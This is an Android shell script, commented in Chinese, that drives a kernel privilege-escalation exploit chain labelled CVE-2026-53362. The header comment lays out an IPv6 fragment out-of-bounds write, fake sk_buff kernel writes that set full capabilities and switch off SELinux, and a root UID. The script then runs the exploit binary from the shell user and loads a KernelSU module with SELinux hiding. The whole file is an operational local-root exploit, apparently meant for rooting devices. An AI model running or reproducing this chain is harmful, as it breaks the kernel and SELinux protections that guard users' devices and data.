#!/system/bin/sh
# ============================================================
# CVE-2026-53362 提权链（IPv6 fraggap 15B 越界写 → sock_rmem_free 5 写）
#
# exp53362 --handoff 单文件完成：
#   tracefs 泄漏 slide/cred/pfn → IPv6 RTHDR/MTU/splice 触发 15B 越界写
#   → 假 sk_buff 链（sock_rmem_free）5 次 32 位写：cap_inheritable/
#   permitted/effective/ambient=0x7fffffff + selinux_state 1→0
#   → setresuid(0,0,0) → ko_patch → 部署 /data/adb/ksud 与模块
#   → finit_module(allow_shell=1) → 恢复 selinux_state.enforcing=1 → 退出
#
# 与 143466/143204 不同：53362 成功后进程退出即可，不挂起、无需 cgroup 处理。
# 用 chain.sh 从 shell(uid2000) 身份调用：cve53362-run.sh <manager_pkg>
# ============================================================
set -u
D=/data/local/tmp
KSU=$D/winpad-ksu
CH=$D/winpad-hb/cve53362
BIN=$CH/exp53362
LOG=$D/cve53362.log
ERR=$D/cve53362.err
KERNEL=$(uname -r)
MGR_PKG=${1:-}

say() { echo "[53362] $*"; }
fail() { say "$*"; echo "FLOW_RESULT=FAIL"; exit 1; }

# 本链要求干净 boot：selinux_state 初始 enforcing=1，且不能已有 kernelsu。
if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
  fail "KernelSU 已加载，请重启到干净 boot 后再跑（本链需要 selinux_state 初始 enforcing=1）"
fi
[ "$(getenforce 2>/dev/null)" = "Enforcing" ] || fail "SELinux 非 Enforcing（当前 $(getenforce 2>/dev/null)），请重启后再跑"

[ -x "$BIN" ] || fail "套件不完整：缺少 exp53362"
[ -r "$KSU/ksu-template.ko" ] || fail "套件不完整：缺少 ksu-template.ko"
[ -x "$KSU/ko_patch" ] || fail "套件不完整：缺少 ko_patch"
[ -x "$KSU/ksud" ] || fail "套件不完整：缺少 ksud"
[ -r "$KSU/syms.txt" ] || fail "套件不完整：缺少 syms.txt"

say "内核 $KERNEL"
say "管理器后端：${MGR_PKG:-unknown}"
say "起点：$(id 2>/dev/null | tr '\n' ' ')"
say "SELinux=$(getenforce 2>/dev/null)；kernelsu=未加载"
rm -f "$LOG" "$ERR" "$D/cve53362_kopatch.log" "$D/cve53362_su.log"

say "运行 exp53362 --handoff（uid2000 起点；约 2-5 秒，含 ko_patch + finit_module）"
setsid "$BIN" --handoff >"$LOG" 2>"$ERR" </dev/null &
PID=$!

STATE=timeout
j=0
while [ "$j" -lt 90 ]; do
  if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then STATE=loaded; break; fi
  if ! kill -0 "$PID" 2>/dev/null; then
    if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then STATE=loaded; else STATE=exited; fi
    break
  fi
  sleep 1
  j=$((j + 1))
done
wait "$PID" 2>/dev/null
RC=$?
say "exp53362 exit=$RC state=$STATE"
[ -s "$LOG" ] && sed 's/^/    /' "$LOG" 2>/dev/null
[ -s "$ERR" ] && say "stderr: $(tail -c 300 "$ERR" 2>/dev/null | tr '\n' ' ')"
[ -s "$D/cve53362_kopatch.log" ] && say "ko_patch: $(cat "$D/cve53362_kopatch.log" 2>/dev/null)"

if ! grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
  fail "KernelSU 模块未加载（见日志 $LOG）"
fi
say "KernelSU 已加载：$(grep '^kernelsu ' /proc/modules)"

say "收尾：ksud install / 特性开关"
/system/bin/su -c "$KSU/ksud install" >/dev/null 2>&1 || say "ksud install 返回非 0（继续）"
for kv in "su_compat=1" "kernel_umount=1" "selinux_hide=1" "adb_root=0"; do
  k=${kv%%=*}
  v=${kv#*=}
  /system/bin/su -c "/data/adb/ksud feature set $k $v" >/dev/null 2>&1
done

ENF=$(getenforce 2>/dev/null)
if [ "$ENF" != "Enforcing" ]; then
  /system/bin/su -c "setenforce 1" >/dev/null 2>&1
fi
say "SELinux=$(getenforce 2>/dev/null)"

SU_OUT=$(/system/bin/su -c 'id; cat /proc/self/status | grep -E "^(Uid|CapEff)"; cat /proc/self/attr/current; /data/adb/ksud -V' 2>/dev/null)
SU_OK=0
echo "$SU_OUT" | grep -q 'uid=0' && SU_OK=1
say "SU_OK=$SU_OK"
if [ "$SU_OK" = "1" ]; then
  say "su 验证通过："
  echo "$SU_OUT" | sed 's/^/    /'
  say "临时 Root：重启后失效；禁止执行 ksud unload"
  echo "FLOW_RESULT=OK"
  exit 0
fi
say "su 验证失败（模块已加载但 su -c id 未返回 uid=0）"
echo "FLOW_RESULT=FAIL"
exit 2
